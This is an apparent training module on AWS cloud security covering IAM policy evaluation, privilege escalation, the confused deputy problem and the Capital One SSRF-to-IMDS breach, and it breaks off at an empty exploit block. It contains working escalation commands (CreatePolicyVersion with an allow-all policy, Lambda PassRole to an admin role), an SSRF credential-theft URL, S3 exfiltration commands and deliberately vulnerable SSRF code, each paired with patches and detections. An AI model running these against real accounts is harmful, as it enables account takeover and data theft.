# Module 13 — Cloud Security

> As a software engineer you already "do cloud": you write Terraform, attach an IAM role to a Lambda, and paste an S3 bucket policy from Stack Overflow. In the cloud, **those lines of configuration are the security perimeter**. There is no firewall in front of the S3 API, and the IAM policy engine is the only thing between the internet and your data. Most large cloud breaches (Capital One, Twitch, Uber 2016, Toyota, countless open buckets) weren't zero-days. They were an SSRF that reached the metadata service, a role that could do `*`, or a bucket policy with `"Principal": "*"`. This module teaches you to evaluate IAM policies the way AWS's engine does, find privilege-escalation paths before attackers do, and build guardrails (SCPs, RCPs, boundaries, policy-as-code) so the next mistake isn't a breach.

## Learning objectives

By the end of this module you will be able to:

- **Explain** the shared responsibility model for IaaS, PaaS and SaaS, and say precisely which controls are yours.
- **Evaluate** any AWS request by hand using the real policy evaluation logic: explicit deny, SCPs, RCPs, resource policies, identity policies, permission boundaries and session policies, conditions, `NotAction`/`NotResource`, and policy variables.
- **Exploit** IAM privilege-escalation primitives (`CreatePolicyVersion`, `AttachUserPolicy`, `PassRole` + Lambda/EC2, `UpdateAssumeRolePolicy`) in a simulated account, and **patch** them with least privilege, permission boundaries and SCPs.
- **Exploit** SSRF → IMDSv1 credential theft (the Capital One chain) and **explain** byte by byte why IMDSv2's PUT, header and hop-limit design stops it.
- **Design** cross-account access without confused-deputy bugs (`ExternalId`, `aws:SourceArn`, `aws:SourceAccount`) and a data perimeter with `aws:PrincipalOrgID`, `aws:ResourceOrgID` and `aws:SourceVpce`.
- **Secure** S3 (Block Public Access, Object Ownership, bucket policies, presigned URLs) and **apply** KMS envelope encryption with key policies and encryption context.
- **Detect** credential theft and escalation with CloudTrail, GuardDuty and Athena queries.
- **Build** a policy-as-code gate for Terraform plans (Python, OPA/Rego, Checkov) that fails CI on public buckets and wildcard IAM.
- **Map** every AWS concept in this chapter to its GCP and Azure equivalent.

## Prerequisites

- Module 06 (HTTP, same-origin), Module 09 (authn vs authz, tokens), Module 10 (**SSRF**: you'll chain it here), Module 05 (envelope encryption basics, HMAC/SigV4 intuition).
- Python 3.10+. No cloud account is needed for the labs. Each LAB.md describes the optional real-AWS version for a **sandbox account you own** (CloudGoat, Pacu, Stratus Red Team).
- Nice to have: AWS CLI v2, Terraform ≥ 1.5, `jq`.

---

## 1. Mental model: the cloud is an API, and IAM is its authorization layer

As a SWE, you know what a request to your own service looks like: authenticate the caller, authorize the action on the resource, execute it. **Every cloud control-plane and data-plane call is exactly that**, on someone else's server, with a policy language you write.

```
  your laptop / CI / EC2 / Lambda                         AWS (one global API surface)
 ┌──────────────────────────────┐   HTTPS + SigV4    ┌───────────────────────────────────────────────────┐
 │ aws s3 cp s3://b/k .          │ ─────────────────► │ 1. AUTHENTICATE: verify SigV4 signature with the   │
 │  credentials:                 │  Authorization:    │    secret for AccessKeyId (AKIA=long-term user,    │
 │   AKIA... / ASIA... + secret  │  AWS4-HMAC-SHA256  │    ASIA=temporary STS) → principal ARN             │
 │   (+ session token)           │  Credential=ASIA.. │ 2. BUILD REQUEST CONTEXT: action=s3:GetObject,     │
 └──────────────────────────────┘  SignedHeaders=..  │    resource=arn:aws:s3:::b/k, aws:SourceIp,        │
                                    Signature=...     │    aws:PrincipalOrgID, aws:SourceVpce, tags, ...   │
                                                      │ 3. AUTHORIZE: policy evaluation logic (§3)         │
                                                      │    SCP · RCP · resource policy · identity policy · │
                                                      │    permission boundary · session policy            │
                                                      │ 4. EXECUTE + LOG (CloudTrail)                      │
                                                      └───────────────────────────────────────────────────┘
```

Three consequences shape everything else in this module:

1. **Credentials are the perimeter.** Anyone holding a valid `AccessKeyId`/`SecretAccessKey`/`SessionToken` triple *is* that principal, from anywhere on the internet (unless you add network conditions). So stealing credentials (from IMDS, env vars, CI logs, git history) is the cloud equivalent of RCE.
2. **Configuration is code, and it's the attack surface.** A bucket policy is a program that decides who can read your data. Review it like code, test it like code, and lint it in CI.
3. **Authorization is a composition of policies owned by different teams.** The app team writes identity policies, the data team writes bucket policies, the platform team writes SCPs, RCPs and boundaries. The result is their *intersection and union* per the evaluation rules, and you must be able to compute it in your head.

> **Interview tip:** When asked "how would you secure X in AWS", structure the answer as *identity* (who can call), *resource* (who can be called on this thing), *network* (from where), *data* (encryption, key policy) and *detection* (CloudTrail/GuardDuty). That is the data-perimeter framing AWS itself uses.

---

## 2. The shared responsibility model

### How it works

The provider secures the **cloud itself** (data centers, hypervisors, the IAM service, the S3 storage fleet). You secure **what you put in the cloud and how you configure it**. Where the line falls depends on the service model:

```
                    On-prem      IaaS (EC2)     PaaS/Containers (ECS/Fargate, Lambda)   SaaS (M365, Salesforce)
 Data & content       YOU          YOU             YOU                                  YOU
 Identity & access    YOU          YOU             YOU                                  YOU (users, SSO, sharing)
 Application code     YOU          YOU             YOU                                  provider
 Runtime/middleware   YOU          YOU             provider (Lambda) / shared (ECS)     provider
 Guest OS, patching   YOU          YOU             provider                             provider
 Network config       YOU          YOU (VPC, SG)   YOU (VPC, SG) / shared               provider
 Hypervisor/hardware  YOU          provider        provider                             provider
 Physical             YOU          provider        provider                             provider
```

Two rows never move to the provider: **data** and **identity and access**. Gartner famously predicted that through 2025, 99% of cloud security failures would be the customer's fault. Whatever the exact number, the breach record agrees.

### How it breaks

- Teams assume "it's managed, so it's secure". RDS is managed, but `PubliclyAccessible=true` with a weak master password is yours. S3 is managed, but the bucket policy is yours.
- "Shared" rows (container runtime on ECS-on-EC2, EKS worker nodes, OS patching on EMR) fall between teams. Write down an owner for each.
- Provider-side vulnerabilities do happen (e.g., cross-tenant issues in Azure such as ChaosDB in Cosmos DB, 2021, or OMIGOD in Azure's OMI agent). Your job there is to **detect and respond** fast and to limit blast radius with your own controls.

> **In production:** Keep a one-page RACI per service you adopt: who patches, who configures network, who owns IAM, who rotates keys, who watches the logs.

---

## 3. AWS IAM in depth

### 3.1 Principals and credentials

| Principal | ARN shape | Credentials | Notes |
|---|---|---|---|
| Root user | `arn:aws:iam::111122223333:root` | email + password (+MFA), root access keys | Can't be restricted by IAM policies, only by SCPs (member accounts). Lock it away: MFA, no access keys. |
| IAM user | `arn:aws:iam::111122223333:user/alice` | password, **long-term access keys `AKIA...`** | Long-lived keys are the #1 leaked credential. Prefer SSO + roles. |
| IAM role | `arn:aws:iam::111122223333:role/app` | none by itself, it is **assumed** | Has a *trust policy* (who may assume) and *permission policies*. |
| Role session | `arn:aws:sts::111122223333:assumed-role/app/session-name` | **temporary `ASIA...` + secret + session token** | What EC2, Lambda, ECS, SSO and CI actually run as. Expires in 15 min to 12 h. |
| Federated user | `arn:aws:sts::...:federated-user/bob` | temporary | `GetFederationToken`; legacy. |
| AWS service | `lambda.amazonaws.com`, `cloudtrail.amazonaws.com` | n/a | Appears in trust policies and resource policies. |
| Anonymous | `"Principal": "*"` with no auth | none | Unsigned requests (e.g. public S3 GET). |

Access key prefixes are worth memorizing for incident response: `AKIA` (long-term IAM user key), `ASIA` (temporary STS credentials), `AROA` (role unique ID), `AIDA` (user unique ID), `AGPA` (group). A leaked `ASIA` key comes with a session token and an expiry. A leaked `AKIA` key works until someone deletes it.

### 3.2 Policy types

```
                           ┌─────────────────────── AWS Organizations ───────────────────────┐
                           │  SCP  (max permissions for PRINCIPALS in member accounts)        │
                           │  RCP  (max permissions on RESOURCES in member accounts)          │
                           └──────────────────────────────────────────────────────────────────┘
   PRINCIPAL side                                               RESOURCE side
 ┌───────────────────────────────────────┐                ┌──────────────────────────────────────┐
 │ identity-based policies (grant)       │                │ resource-based policy (grant)        │
 │   managed (AWS / customer), inline    │                │   S3 bucket policy, KMS key policy,  │
 │ permissions boundary (max for this    │                │   SQS/SNS policy, Lambda resource    │
 │   user/role; grants nothing)          │                │   policy, role TRUST policy, ECR ... │
 │ session policy (max for this session; │                │ VPC endpoint policy (network path)   │
 │   passed at AssumeRole)               │                │ ACLs (legacy S3 ACLs, ...)           │
 └───────────────────────────────────────┘                └──────────────────────────────────────┘
```

Key idea: **only identity-based and resource-based policies grant**. SCPs, RCPs, boundaries, session policies and endpoint policies only **limit** (they are filters). An SCP of `Allow *` grants nothing. It just doesn't filter.

### 3.3 Anatomy of a policy statement

```json
{
  "Version": "2012-10-17",
  "Statement": [{
    "Sid": "ReadOwnPrefix",
    "Effect": "Allow",
    "Action": ["s3:GetObject", "s3:PutObject"],
    "Resource": "arn:aws:s3:::acme-data/home/${aws:username}/*",
    "Condition": {
      "Bool":         { "aws:SecureTransport": "true" },
      "IpAddress":    { "aws:SourceIp": ["203.0.113.0/24"] },
      "StringEquals": { "aws:PrincipalTag/team": ["data", "ml"] }
    }
  }]
}
```

Condition semantics (memorize these; Lab 13a's `selftest.py` pins each one):

- Different **operators** in one `Condition` block are **AND**ed.
- Different **keys** under one operator are **AND**ed.
- Multiple **values** for one key are **OR**ed. For negated operators (`StringNotEquals`) they become **NOR**: the key must match none.
- If the key is **missing** from the request: normal operators → false, `...IfExists` → true, negated operators (`StringNotEquals`, `ArnNotLike`) → **true**, `Null: true` → true.
- `ForAllValues:` over an **empty or missing** multi-valued key is **true**. This is a classic hole: `ForAllValues:StringEquals aws:TagKeys ["env"]` allows a request with *no* tags. Pair it with a `Null` check.
- `ForAnyValue:` over an empty set is false.
- Policy variables like `${aws:username}`, `${aws:PrincipalTag/team}` and `${aws:userid}` are substituted from the context. If the variable is missing, the element doesn't match.
- Actions are **case-insensitive**, resource ARNs are **case-sensitive**, and `*`/`?` wildcards in ARNs **cross `/` and `:`**: `arn:aws:s3:::bucket*` also matches `bucket-prod-secrets`.

### 3.4 The policy evaluation logic (the part to know cold)

This is the algorithm AWS documents as "Policy evaluation logic". Lab 13a's `engine/iam_eval.py` implements it, and you should be able to run it in your head:

```
             request (principal, action, resource, context)
                               │
        ┌──────────────────────▼──────────────────────┐
        │ 1. Is there an explicit DENY in ANY          │── yes ──► DENY (final, nothing overrides it)
        │    applicable policy? (SCP, RCP, resource,   │
        │    identity, boundary, session, endpoint)    │
        └──────────────────────┬──────────────────────┘
                               │ no
        ┌──────────────────────▼──────────────────────┐
        │ 2. Organizations RCPs (resource side, for    │── no ───► implicit DENY
        │    supported services): Allow at EVERY level │
        │    root → OU → account?                      │
        └──────────────────────┬──────────────────────┘
                               │ yes / not applicable
        ┌──────────────────────▼──────────────────────┐
        │ 3. Organizations SCPs (principal side):      │── no ───► implicit DENY
        │    Allow at EVERY level root → OU → account? │
        └──────────────────────┬──────────────────────┘
                               │ yes / not in an org
        ┌──────────────────────▼──────────────────────┐
        │ 4. Resource-based policy allows?             │── yes, same account, names this user ARN
        │                                              │   or this exact session ARN ──► ALLOW
        └──────────────────────┬──────────────────────┘   (boundary/session-policy implicit deny
                               │                           does not reduce it)
        ┌──────────────────────▼──────────────────────┐
        │ 5. Identity-based policy allows?             │── no ───► implicit DENY
        │    (cross-account: needs BOTH 4 and 5)       │           (unless granted at step 4)
        └──────────────────────┬──────────────────────┘
        ┌──────────────────────▼──────────────────────┐
        │ 6. Permissions boundary set? must allow      │── no ───► implicit DENY
        └──────────────────────┬──────────────────────┘
        ┌──────────────────────▼──────────────────────┐
        │ 7. Session policy present? must allow        │── no ───► implicit DENY
        └──────────────────────┬──────────────────────┘
                               ▼
                             ALLOW
```

Worked rules that follow from the flowchart:

1. **Default deny.** No policy mentions it, so it's denied.
2. **Explicit deny always wins.** That includes a deny in a resource policy against an admin, and a deny in an SCP against the account's root user.
3. **Same account:** an Allow in *either* the identity policy *or* the resource policy is enough, subject to the filters. Example: a bucket policy that names `arn:aws:iam::111122223333:user/alice` lets Alice read the bucket even if her identity policies say nothing about S3.
   - If the resource policy names the **account** (`arn:aws:iam::111122223333:root`), it *delegates* to IAM, and the identity policy must also allow.
   - If it names a **role ARN** (not the session), the grant is still capped by the session's boundary and session policy.
4. **Cross-account:** *both* sides must allow. The resource policy in account B must trust account A (or a principal in it), *and* the identity policy in account A must allow the action on B's resource.
5. **Filters intersect:** effective permissions = (identity ∪ same-account resource grants) ∩ SCP ∩ RCP ∩ boundary ∩ session policy, minus every explicit deny.

> **Pitfall:** "We added an SCP that allows only S3, so devs can only use S3." The SCP doesn't grant S3. Devs still need identity policies. And the SCP also blocks the CloudWatch Logs, KMS and STS calls their S3 workflow needs. Most SCPs should be deny-lists (`FullAWSAccess` + targeted `Deny`s).

### 3.5 Each policy type, with vulnerable and patched examples

#### Identity-based: the `NotAction` pitfall

Vulnerable: intended as "everything except IAM".
```json
{ "Effect": "Allow", "NotAction": "iam:*", "Resource": "*" }
```
**Exploit:** This grants every other action in every service, today and forever: `organizations:LeaveOrganization`, `sts:AssumeRole` into any role whose trust policy names the account, `lambda:UpdateFunctionCode` on an existing admin-role function (no `iam:PassRole` needed), `ssm:SendCommand` to admin instances, `kms:Decrypt` on every key that delegates to IAM, and `secretsmanager:GetSecretValue` on everything. `iam:PassRole` itself *is* excluded, but several of these paths don't need it. Lab 13a's `selftest.py` case "NotAction+Allow grants unrelated services" shows the evaluator agreeing.

Patched: enumerate what is needed, and use `NotAction` only with **Deny** in guardrails:
```json
{ "Effect": "Allow", "Action": ["s3:GetObject","s3:PutObject"], "Resource": "arn:aws:s3:::app-uploads/*" }
```
```json
{ "Sid": "DenyAllOutsideApprovedRegions", "Effect": "Deny",
  "NotAction": ["iam:*","organizations:*","sts:*","support:*","cloudfront:*","route53:*"],
  "Resource": "*",
  "Condition": { "StringNotEquals": { "aws:RequestedRegion": ["eu-west-1","us-east-1"] } } }
```
The second is a correct use: *deny* everything except global services outside approved regions.

#### Resource-based: S3 bucket policy

Vulnerable:
```json
{ "Effect": "Allow", "Principal": "*", "Action": "s3:GetObject", "Resource": "arn:aws:s3:::acme-exports/*" }
```
Patched (CloudFront Origin Access Control only, TLS only):
```json
{ "Version": "2012-10-17", "Statement": [
  { "Sid": "CloudFrontOAC", "Effect": "Allow",
    "Principal": { "Service": "cloudfront.amazonaws.com" },
    "Action": "s3:GetObject", "Resource": "arn:aws:s3:::acme-exports/*",
    "Condition": { "StringEquals": { "AWS:SourceArn": "arn:aws:cloudfront::111122223333:distribution/E2EXAMPLE" } } },
  { "Sid": "TLSOnly", "Effect": "Deny", "Principal": "*", "Action": "s3:*",
    "Resource": ["arn:aws:s3:::acme-exports","arn:aws:s3:::acme-exports/*"],
    "Condition": { "Bool": { "aws:SecureTransport": "false" } } } ] }
```

#### Permissions boundary: delegating IAM safely

The problem: developers need to create roles for their Lambdas, but `iam:CreateRole` + `iam:AttachRolePolicy` + `iam:PassRole` = admin. The fix is to let them create roles **only if** the role carries a boundary you control:

```json
{ "Sid": "CreateRolesOnlyWithBoundary", "Effect": "Allow",
  "Action": ["iam:CreateRole","iam:AttachRolePolicy","iam:PutRolePolicy"],
  "Resource": "arn:aws:iam::111122223333:role/app/*",
  "Condition": { "StringEquals": {
     "iam:PermissionsBoundary": "arn:aws:iam::111122223333:policy/AppBoundary" } } },
{ "Sid": "NoBoundaryTampering", "Effect": "Deny",
  "Action": ["iam:DeleteRolePermissionsBoundary","iam:PutRolePermissionsBoundary",
             "iam:CreatePolicyVersion","iam:SetDefaultPolicyVersion","iam:DeletePolicy"],
  "Resource": ["arn:aws:iam::111122223333:policy/AppBoundary","arn:aws:iam::111122223333:role/*"] },
{ "Sid": "PassOnlyAppRoles", "Effect": "Allow", "Action": "iam:PassRole",
  "Resource": "arn:aws:iam::111122223333:role/app/*" }
```

Why it works: every role a developer creates is capped by `AppBoundary`, so attaching `AdministratorAccess` to it yields at most what `AppBoundary` allows. Without the `iam:PermissionsBoundary` condition on **create**, a developer creates an unbounded role and passes it. That's the escalation Lab 13a's stretch goal 4 asks you to write.

#### Session policies

`aws sts assume-role --role-arn ... --policy file://narrow.json` gives a session whose permissions are **role policies ∩ narrow.json**. Use them to hand a sub-task (or an AI agent, see Module 22) a strict subset of a role's power. They can't add anything.

#### SCPs and RCPs: organization guardrails

```json
{ "Version": "2012-10-17", "Statement": [
  { "Sid": "ProtectSecurityTooling", "Effect": "Deny",
    "Action": ["cloudtrail:StopLogging","cloudtrail:DeleteTrail","cloudtrail:UpdateTrail",
               "guardduty:DeleteDetector","guardduty:DisassociateFromMasterAccount",
               "config:StopConfigurationRecorder","organizations:LeaveOrganization"],
    "Resource": "*",
    "Condition": { "ArnNotLike": { "aws:PrincipalArn": "arn:aws:iam::*:role/SecurityBreakGlass" } } },
  { "Sid": "RequireIMDSv2", "Effect": "Deny", "Action": "ec2:RunInstances",
    "Resource": "arn:aws:ec2:*:*:instance/*",
    "Condition": { "StringNotEquals": { "ec2:MetadataHttpTokens": "required" } } },
  { "Sid": "DenyRootUser", "Effect": "Deny", "Action": "*", "Resource": "*",
    "Condition": { "StringLike": { "aws:PrincipalArn": "arn:aws:iam::*:root" } } } ] }
```

**RCPs** (resource control policies, launched late 2024) are the resource-side mirror. They apply to resources in your member accounts for supported services (initially S3, STS, KMS, SQS and Secrets Manager, with the list growing), whoever the caller is. That includes principals **outside** your org, which SCPs can never touch. The canonical RCP enforces a data perimeter:

```json
{ "Sid": "OnlyMyOrgCanTouchMyData", "Effect": "Deny", "Principal": "*",
  "Action": ["s3:*","sqs:*","kms:*","secretsmanager:*","sts:AssumeRole"],
  "Resource": "*",
  "Condition": {
    "StringNotEqualsIfExists": { "aws:PrincipalOrgID": "o-abc123example" },
    "BoolIfExists": { "aws:PrincipalIsAWSService": "false" } } }
```
Even if a developer later writes `"Principal": "*"` on a bucket, external principals are denied.

> **Pitfall:** SCPs don't apply to the **management account** or to **service-linked roles**. Keep workloads out of the management account entirely.

### 3.6 STS, AssumeRole and role chains

```
 alice (AKIA..., account A)                          STS                         role "deploy" (account B)
   │ sts:AssumeRole(RoleArn=B:role/deploy,                                        trust policy:
   │   RoleSessionName=alice, ExternalId?, Policy?, DurationSeconds,                Principal AWS: A:root
   │   SourceIdentity=alice, Tags=...)                                              Condition: sts:ExternalId,
   │──────────────────────────────────────────────►│ check A-side identity policy   aws:PrincipalTag,...
   │                                                │   allows sts:AssumeRole on B:role/deploy
   │                                                │ check B-side TRUST policy allows A's principal
   │◄─────────── ASIA..., secret, session token, expiration ───────────────────────│
   │ (now acting as arn:aws:sts::B:assumed-role/deploy/alice)
   │ sts:AssumeRole(B:role/admin)  ← "role chaining": max session 1h; SourceIdentity persists
```

Points that come up in reviews and interviews:
- **Both sides must allow** for cross-account AssumeRole (Rule 4 above). Same-account trust that names the exact principal ARN doesn't need an identity Allow.
- **Trust policy = resource policy on the role.** `"Principal": {"AWS": "arn:aws:iam::A:root"}` means "any principal in A whose own policies allow it". That's often far more than intended.
- **Role chaining** caps the session at 1 hour and makes attribution harder. Set `sts:SourceIdentity` (it can't be changed down the chain) and require it with a condition, so CloudTrail always shows the human behind a chain.
- **Session tags** (`aws:PrincipalTag/...`) enable ABAC. Mark them non-transitive unless needed, and restrict `sts:TagSession` in trust policies so callers can't set arbitrary tags.
- **`DurationSeconds`**: short by default (1 h). Long sessions mean long theft windows.

### 3.7 Cross-account trust and the confused deputy

**How it works.** A SaaS vendor (say, a cost-analytics product) needs read access to your account. You create a role trusting the vendor's AWS account. The vendor's backend assumes it on your behalf.

**How it breaks: the confused deputy.** The vendor serves thousands of customers from one AWS account. Mallory, another customer, enters **your** role ARN in her settings page. The vendor (the "deputy") assumes your role with its own legitimate credentials and shows your data to Mallory. Your trust policy can't tell the difference: it trusts the vendor's account, and the vendor called.

Vulnerable trust policy:
```json
{ "Effect": "Allow", "Principal": { "AWS": "arn:aws:iam::999988887777:root" }, "Action": "sts:AssumeRole" }
```
Patched: require an **ExternalId** that the vendor generates **per customer**, displays to *you*, and always sends when acting for *your* tenant:
```json
{ "Effect": "Allow",
  "Principal": { "AWS": "arn:aws:iam::999988887777:role/CostAnalyzerIngest" },
  "Action": "sts:AssumeRole",
  "Condition": { "StringEquals": { "sts:ExternalId": "c7f1d0e2-tenant-4411" } } }
```
**Why it works:** The vendor's code does `assume_role(RoleArn=tenant.role_arn, ExternalId=tenant.external_id)`. Mallory controls the role ARN on her tenant, but the ExternalId sent is **her** tenant's ID, which doesn't match your policy. It isn't a secret against the vendor. It's a tenant binding. The vendor must generate it (customers must not be able to choose it) and keep it unique.

The same bug exists for **AWS services acting as deputies**. An SNS topic or S3 bucket policy that allows `"Service": "s3.amazonaws.com"` lets *any* account's S3 bucket send events. Fix it with `aws:SourceArn` / `aws:SourceAccount`:
```json
"Condition": { "ArnLike": { "aws:SourceArn": "arn:aws:s3:::my-bucket" },
               "StringEquals": { "aws:SourceAccount": "111122223333" } }
```

**Detect it:** CloudTrail `AssumeRole` events on vendor roles where `requestParameters.externalId` is absent or unexpected. IAM Access Analyzer flags roles trusting external accounts without conditions.

### 3.8 How the evaluator decides: a worked example

Alice (account A) calls `s3:GetObject` on `arn:aws:s3:::data-b/report.csv` in account B. The org SCP has `FullAWSAccess` plus a region deny. Bucket B's policy allows `arn:aws:iam::A:root`. Alice's identity policy allows `s3:GetObject` on `*`. Alice has a boundary allowing only `s3:Get*` on `arn:aws:s3:::data-*`.

1. Explicit deny anywhere? The region deny: request region is `us-east-1`, which is allowed, so no.
2. RCPs: none attached beyond default, so pass.
3. SCP levels: each has `FullAWSAccess`, so pass.
4. Resource policy: allows A:root → cross-account, so the identity side is needed too.
5. Identity policy: allows → pass.
6. Boundary: `s3:Get*` on `data-*` matches `data-b/report.csv` → pass.
7. No session policy → **ALLOW**.

Change one thing: the bucket policy names `arn:aws:iam::A:user/alice` instead of `A:root`. The result is still ALLOW, because cross-account always needs both sides. Now move Alice into account B and remove her identity policy. The result is **ALLOW** (same account, resource policy names her ARN), and the boundary doesn't stop it. Run these variations in `engine/selftest.py`.

---

## 4. IAM privilege escalation

### How it works

Privilege escalation in IAM means "I can perform an action that results in me (or code I control) having more permissions". Rhino Security Labs catalogued 21+ methods. They fall into four families:

```
 A. Rewrite a policy that applies to me
    iam:CreatePolicyVersion (--set-as-default needs nothing else!)  iam:SetDefaultPolicyVersion
    iam:AttachUserPolicy / AttachGroupPolicy / AttachRolePolicy      iam:PutUserPolicy / PutGroupPolicy / PutRolePolicy
    iam:AddUserToGroup                                               iam:DeleteUserPermissionsBoundary
 B. Become another principal
    iam:CreateAccessKey (on another user)    iam:CreateLoginProfile / UpdateLoginProfile
    iam:UpdateAssumeRolePolicy (+ sts:AssumeRole)   sts:AssumeRole on an over-trusting role
 C. Make a privileged service run MY code (iam:PassRole + ...)
    lambda:CreateFunction + InvokeFunction / CreateEventSourceMapping
    lambda:UpdateFunctionCode on an existing privileged function (no PassRole needed!)
    ec2:RunInstances with an instance profile → IMDS → creds
    glue:CreateDevEndpoint / UpdateDevEndpoint, cloudformation:CreateStack,
    datapipeline:*, sagemaker:CreateNotebookInstance, ecs:RunTask, codebuild:StartBuild ...
 D. Run code inside existing privileged compute
    ssm:SendCommand / ssm:StartSession to an admin instance, ec2-instance-connect:SendSSHPublicKey,
    lambda:UpdateFunctionConfiguration (add a malicious layer)
```

### How it breaks: the lab's vulnerable policy

```json
{ "Sid": "PassRolesToLambda",  "Effect": "Allow", "Action": "iam:PassRole", "Resource": "*" },
{ "Sid": "LambdaDev",          "Effect": "Allow", "Action": "lambda:*",     "Resource": "*" },
{ "Sid": "IterateOnOwnPolicy", "Effect": "Allow",
  "Action": ["iam:CreatePolicyVersion","iam:GetPolicy","iam:GetPolicyVersion","iam:ListPolicyVersions"],
  "Resource": "arn:aws:iam::111122223333:policy/Dev*" },
{ "Sid": "SelfServiceAttach",  "Effect": "Allow", "Action": "iam:AttachUserPolicy",
  "Resource": "arn:aws:iam::111122223333:user/${aws:username}" }
```

Each statement sounds reasonable in a ticket ("devs need to iterate on their policy", "self-service"). Together they give four paths to admin.

### Exploit

```bash
# Path A: rewrite my own managed policy
aws iam create-policy-version --policy-arn arn:aws:iam::111122223333:policy/DevPolicy \
  --policy-document '{"Version":"2012-10-17","Statement":[{"Effect":"Allow","Action":"*","Resource":"*"}]}' \
  --set-as-default
# Path C: hand an admin role to a Lambda I write
cat > h.py <<'EOF'
import boto3
def handler(e, c): return boto3.client("s3").get_object(Bucket="prod-secrets", Key="flag.txt")["Body"].read().decode()
EOF
zip p.zip h.py
aws lambda create-function --function-name x --runtime python3.12 --handler h.handler \
  --role arn:aws:iam::111122223333:role/ops-admin-role --zip-file fileb://p.zip
aws lambda invoke --function-name x /dev/stdout
```

Lab 13a's `exploit/escalate.py` runs all four against the simulator:
```
[+] CreatePolicyVersion --set-as-default     -> GOT FLAG
[+] AttachUserPolicy AdministratorAccess     -> GOT FLAG
[+] AttachUserPolicy ReadOnlyAccess          -> GOT FLAG
[+] PassRole -> Lambda -> Invoke             -> GOT FLAG
```

### Patched code

```json
{ "Sid": "PassOnlyDevLambdaRoles", "Effect": "Allow", "Action": "iam:PassRole",
  "Resource": "arn:aws:iam::111122223333:role/dev-lambda-*",
  "Condition": { "StringEquals": { "iam:PassedToService": "lambda.amazonaws.com" } } },
{ "Sid": "LambdaDev", "Effect": "Allow", "Action": "lambda:*",
  "Resource": "arn:aws:lambda:*:111122223333:function:dev-*" },
{ "Sid": "SelfServiceAttachReadOnlyOnly", "Effect": "Allow", "Action": "iam:AttachUserPolicy",
  "Resource": "arn:aws:iam::111122223333:user/${aws:username}",
  "Condition": { "ArnEquals": { "iam:PolicyARN": "arn:aws:iam::aws:policy/ReadOnlyAccess" } } }
```
Plus a permissions boundary on the developer (`DevBoundary`: the ceiling, plus explicit Deny on policy-rewriting actions) and an SCP that reserves `CreatePolicyVersion`/`SetDefaultPolicyVersion`/boundary deletion for `role/platform-admin`.

### Why the patch works

- `PassRole` is scoped to roles that are themselves low-privilege (`dev-lambda-*`) and to one service, so you can't pass a role to EC2 or Glue.
- `CreatePolicyVersion` is gone from the identity policy, and **also** explicitly denied by the boundary and the SCP. Three independent layers stop the same primitive. If someone attaches `AdministratorAccess` to alice next year, the boundary still caps her and the SCP still denies policy rewrites.
- The ReadOnly self-attach still works (a business need), but the boundary doesn't allow `prod-secrets`. This is the case the lab uses to show that **boundaries cap even AWS-managed policies**.

**What it doesn't cover:** Lambda functions that already exist with privileged roles (`lambda:UpdateFunctionCode` needs no PassRole), privileged EC2 instances reachable via `ssm:SendCommand`, and any other principal with IAM write. Inventory privileged compute and restrict who can modify it.

### How to detect it in production

- CloudTrail (management events, on by default) query in §8. Alert on `CreatePolicyVersion` with `setAsDefault=true`, `Attach*Policy` of `AdministratorAccess`/`*FullAccess`, `UpdateAssumeRolePolicy`, `CreateAccessKey` where `userName` ≠ caller, and `CreateFunction`/`UpdateFunctionConfiguration` with a role in a "privileged roles" list.
- **IAM Access Analyzer**: policy validation in CI (`aws accessanalyzer validate-policy`), unused-access findings, and the custom policy checks `check-no-new-access` / `check-access-not-granted` to block a PR that grants `iam:PassRole` on `*`.
- Offline graph analysis: **PMapper** (`pmapper graph create; pmapper query 'preset privesc *'`), **Cloudsplaining**, **Pacu** `iam__privesc_scan`.
- GuardDuty findings `PrivilegeEscalation:IAMUser/AnomalousBehavior` and `Persistence:IAMUser/AnomalousBehavior`.

> **Interview tip:** When asked "what's the most dangerous IAM permission?", answer **`iam:PassRole` on `*`** (or `iam:*`). Then explain why it's dangerous *only in combination* with a compute-creating action, and how `iam:PassedToService` plus resource scoping fixes it.

---

## 5. The instance metadata service (IMDS), SSRF, and the Capital One breach

### How it works

Every EC2 instance can reach a link-local HTTP service at `169.254.169.254` that returns instance metadata and, crucially, **temporary credentials for the instance's IAM role**:

```
GET /latest/meta-data/iam/security-credentials/            → "webapp-prod-role"
GET /latest/meta-data/iam/security-credentials/webapp-prod-role
{
  "Code" : "Success",
  "Type" : "AWS-HMAC",
  "AccessKeyId" : "ASIA...",
  "SecretAccessKey" : "...",
  "Token" : "IQoJb3JpZ2luX2Vj...",
  "Expiration" : "2026-12-20T18:21:07Z"
}
```

The SDKs fetch these automatically (the credential provider chain: env vars → shared config → web identity → container credentials → IMDS). The service is reachable only from the instance, which is why it has no authentication in **IMDSv1**.

### How it breaks: SSRF

Any bug that makes the server issue an HTTP request to an attacker-chosen URL ("fetch this image URL", webhooks, PDF renderers, XXE, a misconfigured reverse proxy) can ask IMDS for credentials. The response flows back to the attacker, who uses the credentials **from their own machine**:

```
 attacker ──► https://app/fetch?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/ROLE
                    │  app makes the GET from inside the VPC
                    ▼
                 IMDSv1 ── creds ──► app ── response body ──► attacker
 attacker$ export AWS_ACCESS_KEY_ID=ASIA... AWS_SECRET_ACCESS_KEY=... AWS_SESSION_TOKEN=...
 attacker$ aws s3 ls ; aws s3 sync s3://... .
```

### Case study: Capital One (2019)

- **Entry:** A ModSecurity-based WAF running on EC2 was misconfigured so that it could be made to relay requests (SSRF) to arbitrary hosts, including `169.254.169.254`.
- **Credential theft:** The attacker retrieved temporary credentials for the WAF's instance role (reported as `*-WAF-Role`) via IMDSv1.
- **Over-privilege:** That role could `s3:ListAllMyBuckets` and read objects in **over 700 buckets**. A WAF needs none of that.
- **Exfiltration:** `aws s3 sync` of ~30 GB containing data on roughly **106 million** people in the US and Canada (about 140k SSNs and 80k bank account numbers).
- **Detection failure:** The theft wasn't caught by Capital One's monitoring. It was reported months later by a tipster who saw the attacker boasting on GitHub/Slack.
- **Outcome:** An $80M OCC civil penalty and a $190M class-action settlement. The attacker was convicted in 2022.
- **Lessons → controls:** IMDSv2 (released Nov 2019, partly in response), least privilege for instance roles, egress filtering, alerting on instance credentials used from outside AWS (now a GuardDuty finding), and data-perimeter conditions.

### Vulnerable code (Lab 13b `vulnerable/app.py`)

```python
url = q.get("url", [""])[0]
method = q.get("method", ["GET"])[0].upper()
req = urllib.request.Request(url, data=data, method=method, headers=headers)
with urllib.request.urlopen(req, timeout=3) as r:          # any URL, follows redirects
    return self._out(200, r.read())
```

### Exploit

```bash
